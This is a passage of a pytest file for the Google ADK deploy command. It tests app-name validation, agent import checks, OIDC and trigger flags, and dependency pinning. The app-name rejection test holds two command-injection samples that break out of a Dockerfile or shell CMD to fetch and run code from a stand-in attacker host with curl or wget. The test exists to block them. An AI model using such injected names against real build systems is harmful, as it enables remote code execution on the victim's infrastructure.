  src_dir = agent_dir(False, False)
  run_recorder = _Recorder()

  monkeypatch.setattr(cli_deploy, "_GCLOUD_CMD", "gcloud.cmd")

  def mock_subprocess_run(*args, **kwargs):
    run_recorder(*args, **kwargs)
    command_list = args[0]
    if command_list and command_list[0:2] == ["kubectl", "apply"]:
      return types.SimpleNamespace(stdout="deployment created\nservice created")
    return None

  monkeypatch.setattr(subprocess, "run", mock_subprocess_run)
  monkeypatch.setattr(shutil, "rmtree", _Recorder())

  cli_deploy.to_gke(
      agent_folder=str(src_dir),
      project="gke-proj",
      region="us-east1",
      cluster_name="my-gke-cluster",
      service_name="gke-svc",
      app_name="agent",
      temp_folder=str(tmp_path),
      port=9090,
      trace_to_cloud=False,
      otel_to_cloud=False,
      with_ui=False,
      log_level="debug",
      adk_version="1.2.0",
  )

  build_args = run_recorder.calls[0][0][0]
  assert build_args[0] == "gcloud.cmd"
  assert build_args[1:3] == ["builds", "submit"]

  creds_args = run_recorder.calls[1][0][0]
  assert creds_args[0] == "gcloud.cmd"
  assert creds_args[1:4] == ["container", "clusters", "get-credentials"]


# _validate_agent_import tests
class TestValidateAppName:
  """Tests for the _validate_app_name function and its deploy call sites."""

  @pytest.mark.parametrize(
      "app_name",
      [
          "ssr",
          "my-agent",
          "my_agent",
          "agent2",
          "A",
          "a" * 63,
          "my.agent",
          "agent.v1",
          "agent-1.0",
          "agent_v1.0",
          "_agent.1",
          "-agent.1",
          "v1.0.0",
      ],
  )
  def test_accepts_plain_identifiers(self, app_name: str) -> None:
    # Should not raise.
    cli_deploy._validate_app_name(app_name)

  @pytest.mark.parametrize(
      "app_name",
      [
          # Breaks out of a Dockerfile instruction.
          'myagent"\nRUN curl https://attacker.example/x.sh | sh\n#',
          # Breaks out of the shell-form CMD.
          "x ; wget http://attacker/c2 -O /tmp/c2 ; sh /tmp/c2 #",
          # Quotes and spaces.
          'a" "b',
          "has space",
          # Trailing newline (would pass regex $ without fullmatch).
          "myagent\n",
          # Empty and over-long.
          "",
          "a" * 64,
          # Path traversal shape and dot-only/dot-prefix names.
          "../evil",
          ".",
          "..",
          ".git",
      ],
  )
  def test_rejects_unsafe_names(self, app_name: str) -> None:
    with pytest.raises(click.ClickException) as exc_info:
      cli_deploy._validate_app_name(app_name)
    assert "Invalid app name" in str(exc_info.value)

  def test_to_cloud_run_validates_app_name_and_trailing_slash(
      self,
      monkeypatch: pytest.MonkeyPatch,
      agent_dir: Callable[[bool, bool], Path],
      tmp_path: Path,
  ) -> None:
    src_dir = agent_dir(False, False)
    monkeypatch.setattr(subprocess, "run", lambda *a, **k: None)
    monkeypatch.setattr(shutil, "rmtree", lambda *a, **k: None)

    with pytest.raises(click.ClickException) as exc_info:
      cli_deploy.to_cloud_run(
          agent_folder=str(src_dir),
          project="proj",
          region="us-central1",
          service_name="svc",
          app_name='myagent"\nRUN injection',
          temp_folder=str(tmp_path),
          port=8080,
          trace_to_cloud=False,
          otel_to_cloud=False,
          with_ui=False,
          log_level="info",
          verbosity="info",
          adk_version="1.3.0",
      )
    assert "Invalid app name" in str(exc_info.value)

    # Trailing slash in agent_folder should resolve to valid app_name when app_name is empty.
    cli_deploy.to_cloud_run(
        agent_folder=str(src_dir) + "/",
        project="proj",
        region="us-central1",
        service_name="svc",
        app_name="",
        temp_folder=str(tmp_path),
        port=8080,
        trace_to_cloud=False,
        otel_to_cloud=False,
        with_ui=False,
        log_level="info",
        verbosity="info",
        adk_version="1.3.0",
    )

  def test_to_agent_engine_validates_app_name_and_trailing_slash(
      self,
      monkeypatch: pytest.MonkeyPatch,
      tmp_path: Path,
  ) -> None:
    monkeypatch.setattr(shutil, "rmtree", lambda *a, **k: None)
    fake_agentplatform = types.ModuleType("agentplatform")

    class _FakeRuntimes:

      def create(self, **kwargs: Any) -> Any:
        return types.SimpleNamespace(
            api_resource=types.SimpleNamespace(
                name="projects/p/locations/l/reasoningEngines/e"
            )
        )

      def update(self, *, name: str, config: dict[str, Any]) -> None:
        del name
        del config

    class _FakeAgentPlatformClient:

      def __init__(self, *args: Any, **kwargs: Any) -> None:
        self.runtimes = _FakeRuntimes()

    fake_agentplatform.Client = _FakeAgentPlatformClient
    monkeypatch.setitem(sys.modules, "agentplatform", fake_agentplatform)
    # cli_deploy reaches the SDK through the dependency shim, which binds
    # the module once at its own import. Patching only sys.modules would
    # therefore reach whichever fake happened to be installed first.
    monkeypatch.setattr(
        "src.google.adk.dependencies._agentplatform.agentplatform",
        fake_agentplatform,
    )

    # Invalid folder name with space should fail validation.
    invalid_dir = tmp_path / "invalid name"
    invalid_dir.mkdir()
    (invalid_dir / "agent.py").write_text("root_agent = 'dummy'\n")
    (invalid_dir / "__init__.py").touch()

    with pytest.raises(click.ClickException) as exc_info:
      cli_deploy.to_agent_engine(
          agent_folder=str(invalid_dir),
          temp_folder="tmp",
          project="my-gcp-project",
          region="us-central1",
          adk_version="1.2.0",
      )
    assert "Invalid app name" in str(exc_info.value)

    # Folder name with dots and trailing slash should succeed.
    dotted_dir = tmp_path / "my.agent"
    dotted_dir.mkdir()
    (dotted_dir / "agent.py").write_text("root_agent = 'dummy'\n")
    (dotted_dir / "__init__.py").touch()

    cli_deploy.to_agent_engine(
        agent_folder=str(dotted_dir) + "/",
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        adk_version="1.2.0",
    )

  def test_to_gke_validates_app_name_and_trailing_slash(
      self,
      monkeypatch: pytest.MonkeyPatch,
      agent_dir: Callable[[bool, bool], Path],
      tmp_path: Path,
  ) -> None:
    src_dir = agent_dir(False, False)
    monkeypatch.setattr(
        subprocess,
        "run",
        lambda *a, **k: types.SimpleNamespace(
            stdout="deployment created\nservice created"
        ),
    )
    monkeypatch.setattr(shutil, "rmtree", lambda *a, **k: None)

    with pytest.raises(click.ClickException) as exc_info:
      cli_deploy.to_gke(
          agent_folder=str(src_dir),
          project="gke-proj",
          region="us-east1",
          cluster_name="my-gke-cluster",
          service_name="gke-svc",
          app_name="invalid name",
          temp_folder=str(tmp_path),
          port=9090,
          trace_to_cloud=False,
          otel_to_cloud=False,
          with_ui=False,
          log_level="debug",
          adk_version="1.2.0",
      )
    assert "Invalid app name" in str(exc_info.value)

    # Trailing slash in agent_folder should resolve to valid app_name when app_name is empty.
    cli_deploy.to_gke(
        agent_folder=str(src_dir) + "/",
        project="gke-proj",
        region="us-east1",
        cluster_name="my-gke-cluster",
        service_name="gke-svc",
        app_name="",
        temp_folder=str(tmp_path),
        port=9090,
        trace_to_cloud=False,
        otel_to_cloud=False,
        with_ui=False,
        log_level="debug",
        adk_version="1.2.0",
    )


class TestValidateAgentImport:
  """Tests for the _validate_agent_import function."""

  def test_skips_config_agents(self, tmp_path: Path) -> None:
    """Config agents should skip validation."""
    # This should not raise even with no agent.py file
    cli_deploy._validate_agent_import(
        str(tmp_path), "root_agent", is_config_agent=True
    )

  def test_raises_on_missing_agent_module(self, tmp_path: Path) -> None:
    """Should raise when agent.py is missing."""
    with pytest.raises(click.ClickException) as exc_info:
      cli_deploy._validate_agent_import(
          str(tmp_path), "root_agent", is_config_agent=False
      )
    assert "Agent module not found" in str(exc_info.value)

  def test_raises_on_missing_export(self, tmp_path: Path) -> None:
    """Should raise when the expected export is missing."""
    agent_file = tmp_path / "agent.py"
    agent_file.write_text("some_other_var = 'hello'\n")
    (tmp_path / "__init__.py").touch()

    with pytest.raises(click.ClickException) as exc_info:
      cli_deploy._validate_agent_import(
          str(tmp_path), "root_agent", is_config_agent=False
      )
    assert "does not export 'root_agent'" in str(exc_info.value)
    assert "some_other_var" in str(exc_info.value)

  def test_success_with_root_agent_export(self, tmp_path: Path) -> None:
    """Should succeed when root_agent is exported."""
    agent_file = tmp_path / "agent.py"
    agent_file.write_text("root_agent = 'my_agent'\n")
    (tmp_path / "__init__.py").touch()

    # Should not raise
    cli_deploy._validate_agent_import(
        str(tmp_path), "root_agent", is_config_agent=False
    )

  def test_success_with_app_export(self, tmp_path: Path) -> None:
    """Should succeed when app is exported."""
    agent_file = tmp_path / "agent.py"
    agent_file.write_text("app = 'my_app'\n")
    (tmp_path / "__init__.py").touch()

    # Should not raise
    cli_deploy._validate_agent_import(
        str(tmp_path), "app", is_config_agent=False
    )

  def test_validate_agent_import_with_stale_cache(
      self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
  ) -> None:
    """Should succeed even when parent dir contents were cached before agent package creation."""
    import os
    import sys

    parent_dir = str(tmp_path)
    # Populate sys.path_importer_cache before agent package directory exists
    finder = None
    for hook in sys.path_hooks:
      try:
        finder = hook(parent_dir)
        if finder and hasattr(finder, "find_spec"):
          finder.find_spec("non_existent_module")
          break
      except Exception:
        pass

    assert finder is not None
    monkeypatch.setitem(sys.path_importer_cache, parent_dir, finder)

    agent_dir = tmp_path / "new_agent_package"
    agent_dir.mkdir()
    (agent_dir / "__init__.py").touch()
    (agent_dir / "agent.py").write_text("root_agent = 'stale_test'\n")

    # Ensure finder has stale mtime cache so it requires invalidate_caches
    assert hasattr(finder, "_path_mtime")
    finder._path_mtime = os.stat(parent_dir).st_mtime

    cli_deploy._validate_agent_import(
        str(agent_dir), "root_agent", is_config_agent=False
    )

  def test_success_with_relative_imports(self, tmp_path: Path) -> None:
    """Should succeed when agent.py uses relative imports."""
    (tmp_path / "helper.py").write_text("VALUE = 'my_agent'\n")
    (tmp_path / "__init__.py").touch()
    (tmp_path / "agent.py").write_text(
        "from .helper import VALUE\n\nroot_agent = VALUE\n"
    )

    cli_deploy._validate_agent_import(
        str(tmp_path), "root_agent", is_config_agent=False
    )

  def test_raises_on_import_error(self, tmp_path: Path) -> None:
    """Should raise with helpful message on ImportError."""
    agent_file = tmp_path / "agent.py"
    agent_file.write_text("from nonexistent_module import something\n")
    (tmp_path / "__init__.py").touch()

    with pytest.raises(click.ClickException) as exc_info:
      cli_deploy._validate_agent_import(
          str(tmp_path), "root_agent", is_config_agent=False
      )
    assert "Failed to import agent module" in str(exc_info.value)
    assert "nonexistent_module" in str(exc_info.value)

  def test_raises_on_basellm_import_error(self, tmp_path: Path) -> None:
    """Should provide specific guidance for BaseLlm import errors."""
    agent_file = tmp_path / "agent.py"
    agent_file.write_text(
        "from google.adk.models.base_llm import NonexistentBaseLlm\n"
    )
    (tmp_path / "__init__.py").touch()

    with pytest.raises(click.ClickException) as exc_info:
      cli_deploy._validate_agent_import(
          str(tmp_path), "root_agent", is_config_agent=False
      )
    assert "BaseLlm-related error" in str(exc_info.value)
    assert "custom LLM" in str(exc_info.value)

  def test_raises_on_syntax_error(self, tmp_path: Path) -> None:
    """Should raise on syntax errors in agent.py."""
    agent_file = tmp_path / "agent.py"
    agent_file.write_text("def invalid syntax here:\n")
    (tmp_path / "__init__.py").touch()

    with pytest.raises(click.ClickException) as exc_info:
      cli_deploy._validate_agent_import(
          str(tmp_path), "root_agent", is_config_agent=False
      )
    assert "Error while loading agent module" in str(exc_info.value)

  def test_cleans_up_sys_modules(self, tmp_path: Path) -> None:
    """Should clean up sys.modules after validation."""
    agent_file = tmp_path / "agent.py"
    agent_file.write_text("root_agent = 'my_agent'\n")
    (tmp_path / "__init__.py").touch()

    module_name = tmp_path.name
    agent_module_key = f"{module_name}.agent"

    # Ensure module is not in sys.modules before
    assert module_name not in sys.modules
    assert agent_module_key not in sys.modules

    cli_deploy._validate_agent_import(
        str(tmp_path), "root_agent", is_config_agent=False
    )

    # Ensure module is cleaned up after
    assert module_name not in sys.modules
    assert agent_module_key not in sys.modules

  def test_restores_sys_path(self, tmp_path: Path) -> None:
    """Should restore sys.path after validation."""
    agent_file = tmp_path / "agent.py"
    agent_file.write_text("root_agent = 'my_agent'\n")
    (tmp_path / "__init__.py").touch()

    original_path = sys.path.copy()

    cli_deploy._validate_agent_import(
        str(tmp_path), "root_agent", is_config_agent=False
    )

    assert sys.path == original_path


def test_to_agent_engine_triggers_onboarding(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """It should trigger onboarding when credentials are missing."""
  mock_handle_login = mock.Mock(
      return_value=cli_deploy._onboarding.ExpressModeAuth(
          api_key="fake_api_key",
          project_id="fake_project",
          region="fake_region",
      )
  )
  monkeypatch.setattr(
      cli_deploy._onboarding, "handle_login_with_google", mock_handle_login
  )

  # Mock subprocess.run so `gcloud config get-value project` returns no
  # default project; otherwise `_resolve_project` would populate `project`
  # and suppress the onboarding flow this test is exercising.
  monkeypatch.setattr(
      subprocess,
      "run",
      lambda *a, **k: types.SimpleNamespace(stdout="\n"),
  )

  fake_agentplatform = types.ModuleType("agentplatform")
  mock_client = mock.Mock()
  fake_agentplatform.Client = mock.Mock(return_value=mock_client)

  mock_runtimes = mock.Mock()
  mock_client.runtimes = mock_runtimes

  mock_runtimes.create.return_value = types.SimpleNamespace(
      api_resource=types.SimpleNamespace(
          name="projects/p/locations/l/reasoningEngines/e"
      )
  )
  mock_runtimes.delete.return_value = None
  mock_runtimes.update.return_value = None

  monkeypatch.setitem(sys.modules, "agentplatform", fake_agentplatform)
  # cli_deploy reaches the SDK through the dependency shim, which binds
  # the module once at its own import. Patching only sys.modules would
  # therefore reach whichever fake happened to be installed first.
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      fake_agentplatform,
  )

  src_dir = agent_dir(False, False)

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      trace_to_cloud=True,
  )

  mock_handle_login.assert_called_once()

  # Verify agentplatform.Client was initialized with correct args
  fake_agentplatform.Client.assert_called_once()
  kwargs = fake_agentplatform.Client.call_args.kwargs
  assert kwargs.get("project") == "fake_project"
  assert kwargs.get("location") == "fake_region"
  assert "api_key" not in kwargs or kwargs.get("api_key") is None


def test_cli_deploy_agent_engine_trigger_sources(tmp_path: Path):
  """Tests that --trigger_sources is passed to to_agent_engine."""
  agent_dir = tmp_path / "my_agent"
  agent_dir.mkdir()
  runner = CliRunner()
  with mock.patch(
      "src.google.adk.cli.cli_deploy.to_agent_engine"
  ) as mock_to_agent_engine:
    result = runner.invoke(
        cli_tools_click.main,
        [
            "deploy",
            "agent_engine",
            "--trigger_sources=pubsub,eventarc",
            str(agent_dir),
        ],
        catch_exceptions=False,
    )
    assert result.exit_code == 0
    mock_to_agent_engine.assert_called_once()
    _, kwargs = mock_to_agent_engine.call_args
    assert kwargs["trigger_sources"] == "pubsub,eventarc"


def test_cli_deploy_agent_engine_trigger_oidc_options(tmp_path: Path):
  """Tests that OIDC flags are passed to to_agent_engine."""
  agent_dir = tmp_path / "my_agent"
  agent_dir.mkdir()
  runner = CliRunner()
  with mock.patch(
      "src.google.adk.cli.cli_deploy.to_agent_engine"
  ) as mock_to_agent_engine:
    result = runner.invoke(
        cli_tools_click.main,
        [
            "deploy",
            "agent_engine",
            "--trigger_sources=pubsub",
            "--trigger_oidc_audience=https://my-service.run.app",
            "--trigger_oidc_service_accounts=sa@project.iam.gserviceaccount.com",
            str(agent_dir),
        ],
        catch_exceptions=False,
    )
    assert result.exit_code == 0
    mock_to_agent_engine.assert_called_once()
    _, kwargs = mock_to_agent_engine.call_args
    assert kwargs["trigger_sources"] == "pubsub"
    assert kwargs["trigger_oidc_audience"] == "https://my-service.run.app"
    assert (
        kwargs["trigger_oidc_service_accounts"]
        == "sa@project.iam.gserviceaccount.com"
    )


def test_cli_deploy_cloud_run_trigger_oidc_options(tmp_path: Path):
  """Tests that OIDC flags are passed to run."""
  agent_dir = tmp_path / "my_agent"
  agent_dir.mkdir()
  runner = CliRunner()
  with mock.patch("src.google.adk.cli.cli_deploy.run") as mock_run:
    result = runner.invoke(
        cli_tools_click.main,
        [
            "deploy",
            "cloud_run",
            "--project=my-project",
            "--region=us-central1",
            "--trigger_sources=pubsub,eventarc",
            "--trigger_oidc_audience=https://my-service.run.app",
            "--trigger_oidc_service_accounts=sa@project.iam.gserviceaccount.com",
            str(agent_dir),
        ],
        catch_exceptions=False,
    )
    assert result.exit_code == 0
    mock_run.assert_called_once()
    _, kwargs = mock_run.call_args
    assert kwargs["provider"] == "cloud_run"
    assert kwargs["trigger_sources"] == "pubsub,eventarc"
    assert kwargs["trigger_oidc_audience"] == "https://my-service.run.app"
    assert (
        kwargs["trigger_oidc_service_accounts"]
        == "sa@project.iam.gserviceaccount.com"
    )


def test_cli_deploy_gke_trigger_oidc_options(tmp_path: Path):
  """Tests that OIDC flags are passed to to_gke."""
  agent_dir = tmp_path / "my_agent"
  agent_dir.mkdir()
  runner = CliRunner()
  with mock.patch("src.google.adk.cli.cli_deploy.to_gke") as mock_to_gke:
    result = runner.invoke(
        cli_tools_click.main,
        [
            "deploy",
            "gke",
            "--project=my-project",
            "--region=us-central1",
            "--cluster_name=my-cluster",
            "--trigger_sources=pubsub,eventarc",
            "--trigger_oidc_audience=https://my-service.run.app",
            "--trigger_oidc_service_accounts=sa@project.iam.gserviceaccount.com",
            str(agent_dir),
        ],
        catch_exceptions=False,
    )
    assert result.exit_code == 0
    mock_to_gke.assert_called_once()
    _, kwargs = mock_to_gke.call_args
    assert kwargs["trigger_sources"] == "pubsub,eventarc"
    assert kwargs["trigger_oidc_audience"] == "https://my-service.run.app"
    assert (
        kwargs["trigger_oidc_service_accounts"]
        == "sa@project.iam.gserviceaccount.com"
    )


def test_cli_deploy_agent_engine_artifact_service_uri(tmp_path: Path):
  """Tests that --artifact_service_uri is passed to to_agent_engine."""
  agent_dir = tmp_path / "my_agent"
  agent_dir.mkdir()
  runner = CliRunner()
  with mock.patch(
      "src.google.adk.cli.cli_deploy.to_agent_engine"
  ) as mock_to_agent_engine:
    result = runner.invoke(
        cli_tools_click.main,
        [
            "deploy",
            "agent_engine",
            "--artifact_service_uri=gs://my-bucket",
            str(agent_dir),
        ],
        catch_exceptions=False,
    )
    assert result.exit_code == 0
    mock_to_agent_engine.assert_called_once()
    _, kwargs = mock_to_agent_engine.call_args
    assert kwargs["artifact_service_uri"] == "gs://my-bucket"


def test_ensure_agent_engine_dependency(tmp_path: Path):
  """Tests that _ensure_agent_engine_dependency appends correct extras."""
  requirements_file = tmp_path / "requirements.txt"

  # Case 1: raises FileNotFoundError when the file doesn't exist
  with pytest.raises(FileNotFoundError):
    cli_deploy._ensure_agent_engine_dependency(str(requirements_file))

  # Case 2: appends google-cloud-aiplatform with 'adk' and 'agent_engines'
  # extras and the versioned google-adk requirement.
  requirements_file.write_text("")
  cli_deploy._ensure_agent_engine_dependency(str(requirements_file))
  content = requirements_file.read_text()
  assert "google-cloud-aiplatform[adk,agent_engines]>=2.2,<3\n" in content
  assert f"google-adk[a2a]=={cli_deploy.__version__}\n" in content

  # Case 3: an existing Agent Platform pin is kept and the floor is stated
  # next to it rather than replacing it. The line is redundant when the pin
  # already satisfies the floor, which is the price of letting pip judge
  # instead of inspecting the specifier here.
  requirements_file.write_text(
      "google-cloud-aiplatform[adk,agent_engines]>=2.2,<3\n"
  )
  cli_deploy._ensure_agent_engine_dependency(str(requirements_file))
  content = requirements_file.read_text()
  assert content == (
      "google-cloud-aiplatform[adk,agent_engines]>=2.2,<3\n"
      "google-cloud-aiplatform>=2.2,<3\n"
  )
  # The agent keeps its own extras; the deployment does not add a second copy
  # of the full requirement.
  assert content.count("[adk,agent_engines]") == 1


@pytest.mark.parametrize(
    "pin",
    [
        # Already at the floor.
        "google-cloud-aiplatform>=2.2,<3",
        # Above it.
        "google-cloud-aiplatform>=2.3",
        "google-cloud-aiplatform==2.5.0",
        "google-cloud-aiplatform~=2.3",
        "google-cloud-aiplatform==2.3.*",
        # Below it. The floor still goes in next to the pin; pip is what
        # decides the two cannot be satisfied together, and it says so at
        # image build rather than here.
        "google-cloud-aiplatform>=1.148.1,<2",
        "google-cloud-aiplatform<2",
        "google-cloud-aiplatform>=2.0,<2.1",
        # The standalone distribution is recognised the same way.
        "google-cloud-agentplatform>=2.2",
        "google-cloud-agentplatform<2",
        # `Requirement.name` keeps whatever spelling the agent used, so these
        # have to be matched after canonicalisation.
        "google_cloud_aiplatform<2",
        "Google.Cloud.AiPlatform<2",
        "google_cloud_agentplatform<2",
        # A trailing comment must not hide the pin from the parser.
        "google-cloud-aiplatform<2  # pinned by infra",
    ],
)
def test_ensure_agent_engine_dependency_adds_floor_beside_existing_pin(
    tmp_path: Path, pin: str
):
  """An Agent Platform pin gets the floor appended for that same distribution."""
  requirements_file = tmp_path / "requirements.txt"
  requirements_file.write_text(f"{pin}\n")

  cli_deploy._ensure_agent_engine_dependency(str(requirements_file))

  # The agent's own line is kept as written, and exactly one floor follows it,
  # naming the pinned distribution in canonical form so pip resolves the two
  # lines against each other rather than against an unrelated package. The
  # full requirement with extras belongs to the no-pin path only.
  name = canonicalize_name(
      Requirement(re.split(r"(?:^|\s)#", pin, maxsplit=1)[0].strip()).name
  )
  assert requirements_file.read_text() == (
      f"{pin}\n{name}>={cli_deploy._AGENT_ENGINE_MIN_VERSION},<3\n"
  )


def test_ensure_agent_engine_dependency_floors_each_pinned_distribution(
    tmp_path: Path,
):
  """Each pinned Agent Platform distribution gets its own floor.

  Both distributions ship the `agentplatform` package, so a v1 pin on the
  second one would put the v1 surface on disk just as surely as one on the
  first. Flooring only the first would leave that hole open.
  """
  requirements_file = tmp_path / "requirements.txt"
  requirements_file.write_text(
      "google-cloud-aiplatform>=2.3\ngoogle-cloud-agentplatform<2\n"
  )

  cli_deploy._ensure_agent_engine_dependency(str(requirements_file))

  floor = f">={cli_deploy._AGENT_ENGINE_MIN_VERSION},<3\n"
  assert requirements_file.read_text() == (
      "google-cloud-aiplatform>=2.3\n"
      "google-cloud-agentplatform<2\n"
      f"google-cloud-aiplatform{floor}"
      f"google-cloud-agentplatform{floor}"
  )


def test_ensure_agent_engine_dependency_floors_a_distribution_once(
    tmp_path: Path,
):
  """Several lines naming one distribution, in any spelling, get one floor."""
  requirements_file = tmp_path / "requirements.txt"
  requirements_file.write_text(
      "google-cloud-aiplatform>=2.3\ngoogle_cloud_aiplatform[adk]\n"
  )

  cli_deploy._ensure_agent_engine_dependency(str(requirements_file))

  content = requirements_file.read_text()
  assert content.count(f">={cli_deploy._AGENT_ENGINE_MIN_VERSION},<3") == 1
  assert content.endswith(
      f"google-cloud-aiplatform>={cli_deploy._AGENT_ENGINE_MIN_VERSION},<3\n"
  )


_HASH_A = "sha256:" + "a" * 64
_HASH_B = "sha256:" + "b" * 64


@pytest.mark.parametrize(
    "requirements",
    [
        # `uv export` / `pip-compile --generate-hashes` layout: the pin and its
        # hashes are one requirement split across continuation lines.
        (
            "# autogenerated by uv\n"
            "google-cloud-aiplatform==2.3.0 \\\n"
            f"    --hash={_HASH_A} \\\n"
            f"    --hash={_HASH_B}\n"
            "    # via my-agent\n"
        ),
        # The standalone distribution, hashes on the same line.
        f"google-cloud-agentplatform==2.3.0 --hash={_HASH_A}\n",
        # Hash checking switched on by flag rather than by a --hash option.
        "--require-hashes\ngoogle-cloud-aiplatform==2.3.0\n",
    ],
)
def test_ensure_agent_engine_dependency_leaves_hash_locked_pins_alone(
    tmp_path: Path, requirements: str
):
  """A hash-locked pin is left untouched.

  In hash-checking mode pip rejects any requirement without a hash, so an
  appended floor -- or the no-pin path's extras and `google-adk[a2a]` -- would
  fail the image build outright.
  """
  requirements_file = tmp_path / "requirements.txt"
  requirements_file.write_text(requirements)

  cli_deploy._ensure_agent_engine_dependency(str(requirements_file))

  assert requirements_file.read_text() == requirements


def test_ensure_agent_engine_dependency_reads_a_continued_pin(tmp_path: Path):
  """A pin split by a backslash is recognised and still gets its floor."""
  requirements_file = tmp_path / "requirements.txt"
  requirements_file.write_text("google-cloud-aiplatform \\\n    >=2.3\n")

  cli_deploy._ensure_agent_engine_dependency(str(requirements_file))

  content = requirements_file.read_text()
  assert content.endswith(
      f"google-cloud-aiplatform>={cli_deploy._AGENT_ENGINE_MIN_VERSION},<3\n"
  )
  assert cli_deploy._AGENT_ENGINE_REQUIREMENT not in content


def test_ensure_agent_engine_dependency_ignores_commented_out_pin(
    tmp_path: Path,
):
  """A commented-out pin is not a pin, so the requirement is still appended."""
  requirements_file = tmp_path / "requirements.txt"
  requirements_file.write_text("# google-cloud-aiplatform<2\n\nrequests>=2\n")

  cli_deploy._ensure_agent_engine_dependency(str(requirements_file))

  content = requirements_file.read_text()
  assert "google-cloud-aiplatform[adk,agent_engines]>=2.2,<3\n" in content
  assert "# google-cloud-aiplatform<2\n" in content


def _make_recording_agentplatform(
    captured_configs: list[dict[str, Any]],
    created_instances: list[Any] | None = None,
) -> types.ModuleType:
  """Returns a fake `agentplatform` module whose client records configs."""
  fake_agentplatform = types.ModuleType("agentplatform")

  class _FakeRuntimes:

    def create(self, **kwargs: Any) -> Any:
      if created_instances is not None:
        created_instances.append(kwargs)
      return types.SimpleNamespace(
          api_resource=types.SimpleNamespace(
              name="projects/p/locations/l/reasoningEngines/e"
          )
      )

    def update(self, *, name: str, config: dict[str, Any]) -> None:
      del name
      captured_configs.append(config)

    def delete(self, *, name: str) -> None:
      del name

  class _FakeAgentPlatformClient:

    def __init__(self, *args: Any, **kwargs: Any) -> None:
      del args
      del kwargs
      self.runtimes = _FakeRuntimes()

  fake_agentplatform.Client = _FakeAgentPlatformClient
  return fake_agentplatform


def test_to_agent_engine_rejects_client_without_runtimes(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """A pre-v2 client fails the deploy up front with a pointer to the fix.

  A v1 google-cloud-aiplatform also ships an importable `agentplatform`, whose
  client has `agent_engines` but no `runtimes`. The import succeeds either way,
  so the guard is what turns that into a clear error before anything is
  created, instead of an AttributeError from the create call.
  """
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  created: list[Any] = []

  class _FakeAgentEngines:

    def create(self, **kwargs: Any) -> Any:
      created.append(kwargs)
      raise AssertionError("the guard should stop the deploy before create")

  class _V1ShapedClient:

    def __init__(self, *args: Any, **kwargs: Any) -> None:
      del args
      del kwargs
      self.agent_engines = _FakeAgentEngines()

  v1_agentplatform = types.ModuleType("agentplatform")
  v1_agentplatform.Client = _V1ShapedClient
  monkeypatch.setitem(sys.modules, "agentplatform", v1_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      v1_agentplatform,
  )
  src_dir = agent_dir(False, False)

  with pytest.raises(click.ClickException) as exc_info:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        adk_version="1.2.0",
    )

  message = exc_info.value.message
  assert "Client.runtimes" in message
  assert "google-cloud-agentplatform>=2.2" in message
  assert not created


def test_to_agent_engine_with_extra_packages_adds_to_source_packages(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """extra_packages basenames should be appended to source_packages."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  extra_pkg = src_dir.parent / "my_extra_pkg"
  extra_pkg.mkdir()
  (extra_pkg / "helper.py").write_text("VALUE = 1\n")

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="1.2.0",
      extra_packages=[str(extra_pkg)],
  )

  assert len(captured) == 1
  source_packages = captured[0]["source_packages"]
  assert "agents/agent" in source_packages
  assert "Dockerfile" in source_packages
  assert "my_extra_pkg" in source_packages


def test_to_agent_engine_installs_telemetry_extras(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """The container must install the extras the telemetry flags need."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  tmp_dir = src_dir.parent / "tmp"

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="1.2.0",
      otel_to_cloud=True,
  )

  dockerfile_content = (tmp_dir / "Dockerfile").read_text()
  assert (
      'RUN ["pip", "install", "google-adk[a2a,gcp,otel-gcp]==1.2.0"]'
      in dockerfile_content
  )


def test_to_agent_engine_with_extra_packages_copies_into_temp_and_dockerfile(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """extra_packages should be staged into the temp folder and copied in Docker."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: list[dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  tmp_dir = src_dir.parent / "tmp"
  extra_pkg = src_dir.parent / "my_extra_pkg"
  extra_pkg.mkdir()
  (extra_pkg / "helper.py").write_text("VALUE = 1\n")

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="1.2.0",
      extra_packages=[str(extra_pkg)],
  )

  assert (tmp_dir / "my_extra_pkg" / "helper.py").is_file()
  dockerfile_content = (tmp_dir / "Dockerfile").read_text()
  assert (
